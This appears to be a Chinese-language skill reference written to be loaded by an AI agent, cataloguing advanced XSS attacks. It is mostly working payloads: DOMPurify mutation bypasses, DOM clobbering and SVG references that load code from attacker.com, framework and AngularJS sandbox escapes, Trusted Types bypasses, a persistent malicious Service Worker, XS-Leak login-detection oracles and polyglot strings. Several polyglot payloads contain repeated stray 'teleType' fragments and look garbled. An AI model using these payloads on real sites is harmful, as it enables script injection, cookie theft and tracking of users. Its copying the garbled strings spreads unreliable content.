# 高级 XSS 技巧 — 补充参考

> **加载触发条件**：当 agent 需要核心 SKILL.md 之外的现代框架 XSS、mXSS、DOM Clobbering、Trusted Types 绕过或 Service Worker 持久化技术时加载。

## 1. mXSS（Mutation XSS）

浏览器 HTML 解析器"修复"标记的方式与 sanitizer 的预期不同，导致看似无害的 HTML 在插入 DOM 后变异为可执行 payload。

### 核心机制
Sanitizer 解析 HTML → 生成安全输出 → 浏览器在 `innerHTML` 赋值期间重新解析 → 变异产生可执行节点。

### DOMPurify 绕过模式

**命名空间混淆（SVG/MathML → HTML 回上下文）：**
```html
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img src=1 onerror=alert(1)&gt;">
```
解析器将内容视为 MathML，但浏览器在 `<mtext>` 内部切换到 HTML 集成点，导致 `<img>` 变为可执行。

**`<noscript>` 解析差异：**
```html
<noscript><style></noscript><img src=x onerror=alert(1)>
```
DOMPurify（scripting 启用）认为 `<style>` 吞掉了其余全部内容。而处于 `scripting=false` 上下文中的浏览器把 `<img>` 视为兄弟节点。

**表单/表格重构：**
```html
<form><math><mtext></form><form><mglyph><svg><mpath><set attributeName=onmouseover to=alert(1)>
```
浏览器树构建器会自动闭合第一个 form 并重构结构，产生意料之外的活跃元素。

### 关键原则
测试方法：sanitizer 输出 → `element.innerHTML = sanitized` → 检查实际 DOM。如果 DOM 与 sanitizer 预期的树不同，则可能存在 mutation XSS。

---

## 2. DOM Clobbering

通过注入带有特定 `id` 或 `name` 属性的 HTML 元素，覆盖 JavaScript 变量/属性。

### 基础 Clobbering
```html
<!-- Clobber window.x -->
<img id=x>
<!-- Now window.x === the <img> element -->

<!-- Clobber nested: window.x.y -->
<form id=x><img id=y></form>
<!-- window.x.y === the <img> element -->

<!-- Clobber window.x.y via <a> href (toString = href) -->
<a id=x href="javascript:alert(1)">
<!-- String(window.x) === "javascript:alert(1)" -->
```

### HTMLCollection Clobbering（类数组）
```html
<a id=x>1</a><a id=x>2</a>
<!-- window.x is HTMLCollection [a, a] -->
<!-- window.x[0], window.x[1] accessible -->
```

### 深层属性 Clobbering（3 层以上）
```html
<form id=x name=y><input id=z></form>
<!-- document.x.y.z exists -->
```

### 利用模式
如果代码执行 `if (window.config) { url = window.config.url; }` 且 `config` 未定义：
```html
<a id=config href="https://attacker.com/evil.js">
```
此时代码会加载攻击者控制的 URL。

### 防御检查
使用 `typeof x !== 'undefined'` 或 `x instanceof Object` 的代码有时可被绕过，因为 DOM 元素本身就是对象。

---

## 3. 现代框架 XSS

### React
- `dangerouslySetInnerHTML={{__html: userInput}}` — 如果 userInput 未经净化则直接导致 XSS
- `href={userInput}` 用于 `<a>` — React 不会阻止 `javascript:` 协议
- SSR hydration 不匹配 — 服务端渲染的 HTML 与客户端预期不一致，可能出现悬空标记（dangling markup）
- `eval()` 放在 `useEffect` 中并处理用户数据

### Vue.js
- `v-html="userInput"` — 等价于 innerHTML，不做净化
- SSR 模式下通过 `{{ }}` 进行服务端模板注入
- `v-bind:href` / `:href` 接受 `javascript:` URI
- 组件 `is` 属性接收用户输入 → 动态组件注入

### Angular
- `bypassSecurityTrustHtml()` / `bypassSecurityTrustUrl()` — 显式标记信任
- Angular Universal SSR 模板注入
- 绕过 sanitizer 的 `[innerHTML]` 绑定
- 较旧的 Angular.js (1.x) sandbox 逃逸对遗留应用仍然有效：
```
{{constructor.constructor('alert(1)')()}}
{{'a]'.constructor.prototype.charAt=[].join;$eval('x=1}alert(1)//')}}
```

### Next.js / Nuxt
- `getServerSideProps` 返回未净化的数据，再由 `dangerouslySetInnerHTML` 渲染
- API 路由在未编码的情况下回显输入
- `_document.js` 自定义 head 注入

---

## 4. Trusted Types 绕过

Trusted Types 强制要求 DOM XSS sink 只接受类型化对象，而非原始字符串。绕过需要找到策略或 sink 上的缺口。

### 寻找绕过向量
1. **存在默认策略** — 寻找净化能力薄弱的 `trustedTypes.createPolicy('default', ...)`
2. **带直通（passthrough）的策略** — `createHTML: (s) => s` 实际上使保护失效
3. **未被 TT 覆盖的 sink** — `document.cookie`、`window.name`、`location.href`（导航类 sink）
4. **`eval` 类策略** — 如果 `createScript` 过于宽松
5. **用 DOM clobbering 覆盖策略名** — 如果检查不严格，可 clobber `trustedTypes`

### 不受 TT 保护的 sink
```javascript
window.name = payload;       // persists across navigations
document.cookie = payload;   // cookie injection
location.href = payload;     // navigation-based XSS
location.hash = payload;     // fragment injection
window.open(payload);        // popup with javascript:
```

### 策略滥用
```javascript
// If a policy does basic tag stripping but misses event handlers:
const p = trustedTypes.createPolicy('sanitize', {
  createHTML: s => s.replace(/<script>/gi, '')
});
// Bypass: <img onerror=alert(1) src=x>
```

---

## 5. Service Worker XSS 持久化

### 注册恶意 Service Worker
如果 XSS 允许脚本执行且 scope 允许注册 SW：
```javascript
navigator.serviceWorker.register('/sw.js', {scope: '/'})
```

### 通过 importScripts 自包含 SW
```javascript
// If you control a JS file or can inject via upload:
self.addEventListener('fetch', e => {
  if (e.request.url.includes('/target-page')) {
    e.respondWith(new Response('<script>alert(document.cookie)</script>', 
      {headers: {'Content-Type': 'text/html'}}));
  }
});
```

### 持久化价值
- 在 XSS payload 被清理/修补后，SW 依然持久存在
- 拦截其 scope 内的所有 fetch 请求
- 可向每次页面加载注入，直到 SW 被注销
- 在页面刷新、标签页关闭/重开之后仍然存活

### 前置条件
- HTTPS（或 localhost）
- SW 脚本必须由同源提供，并具有有效的 JS content-type
- scope 受限于 SW 脚本所在目录及其下级目录

---

## 6. PDF/SVG/XML XSS 向量

### PDF XSS（浏览器中的 Adobe reader）
```
/page.pdf#a]%0d/teleType(alert(1))%0d[/a
```

### SVG Polyglot
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script>alert(1)</script>
    </body>
  </foreignObject>
</svg>
```

### SVG `<use>` 外部引用
```html
<svg><use href="https://attacker.com/evil.svg#xss"></use></svg>
```

### MathML XSS
```html
<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">click</maction></math>
```

---

## 7. XS-Leaks 与侧信道（进阶）

### 基于时序的检测
```javascript
// Detect if user is logged in to target site
let t0 = performance.now();
fetch('https://target.com/api/me', {mode: 'no-cors'});
let t1 = performance.now();
// Authenticated responses are larger/slower → timing oracle
```

### 帧计数
```javascript
let w = window.open('https://target.com/search?q=SECRET');
setTimeout(() => {
  // w.length = number of iframes in response
  // Different result count → different frame count → oracle
  console.log(w.length);
}, 2000);
```

### 错误事件预言机
```javascript
// Image loads successfully only for authenticated users
let img = new Image();
img.onload = () => { /* user is logged in */ };
img.onerror = () => { /* user is not logged in */ };
img.src = 'https://target.com/avatar.png';
```

### 缓存探测
```javascript
// Check if resource is cached (= user visited target page)
let t0 = performance.now();
fetch('https://target.com/static/logo.png', {cache: 'force-cache', mode: 'no-cors'});
let t1 = performance.now();
// Cached: fast. Not cached: slow.
```

---

## 8. Polyglot XSS Payloads

可在多种上下文中生效的单一 payload：

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%%0teleType%0teleType1teleType22teleType33teleType44teleType55teleType66teleType77[7teleType]teleType8teleType9teleType0teleType/teleType*'teleType"*/
</teleType>%0teleType<teleType>alert(1)</teleType>

javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html " onmouseover=/*<svg/*/onload=alert()//>

-->'"/></sCript><dETAILS/+/teleType/+=teleType/OnToggle=alert()>

'"-->]]>*/</script></style></title></textarea><!--<p class="--><img src=x onerror=alert()>">
```

---

## 9. 浏览器特定技巧

### Chrome 特有技巧
- `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` — 动画事件
- Blink 特有的 `<template>` 内容解析

### Firefox 特有技巧  
- `<math><mrow xlink:type="simple" xlink:href="javascript:alert(1)">click</mrow></math>`
- `-moz-binding` CSS（已废弃，但有时仍出现在遗留环境中）

### Safari 特有技巧
- `<input onfocus=alert(1) autofocus type=search incremental=true>`
- WebKit 特有的 `<marquee>` 事件处理器
